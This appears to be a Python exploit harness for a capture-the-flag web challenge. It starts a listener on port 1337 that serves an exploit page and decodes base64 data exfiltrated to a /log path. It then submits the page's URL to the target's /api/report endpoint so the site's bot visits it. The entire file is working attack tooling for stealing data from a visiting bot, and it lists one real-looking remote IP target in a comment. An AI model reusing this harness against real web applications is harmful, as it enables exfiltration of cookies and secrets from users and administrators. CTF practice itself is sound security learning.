import http.server
import socketserver
import threading
import requests
import base64
import time
import sys

EXPLOIT_PORT = 1337
TARGET_WEB_URL = "http://localhost:20011"
# TARGET_WEB_URL = "http://46.225.117.62:20065"
CALLBACK_URL = f"http://host.docker.internal:{EXPLOIT_PORT}/exploit.html"

class ExploitServer(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if "/log" in self.path:
            try:
                b64_data = self.path.split("data=")[1]
                decoded_data = base64.b64decode(b64_data).decode()
                print(f"\n[!] Response: \033[92m{decoded_data}\033[0m\n")
            except Exception as e:
                print(f"[-] Error: {e}")
            
            self.send_response(200)
            self.end_headers()
            sys.exit(0)
        else:
            return super().do_GET()

    def log_message(self, format, *args):
        return

def start_server():
    with socketserver.TCPServer(("0.0.0.0", EXPLOIT_PORT), ExploitServer) as httpd:
        httpd.serve_forever()

if __name__ == "__main__":
    server_thread = threading.Thread(target=start_server, daemon=True)
    server_thread.start()
    time.sleep(2)

    print(f"[*] Sending exploit link to Bot: {CALLBACK_URL}")
    try:
        payload = {"url": CALLBACK_URL}
        r = requests.post(f"{TARGET_WEB_URL}/api/report", json=payload)
        if r.status_code == 200:
            print("[+] Exploit sent successfully! Waiting for the flag...")
        else:
            print(f"[-] Bot error: {r.text}")
    except Exception as e:
        print(f"[-] Cannot connect to CTF Server: {e}")

    while True:
        time.sleep(1)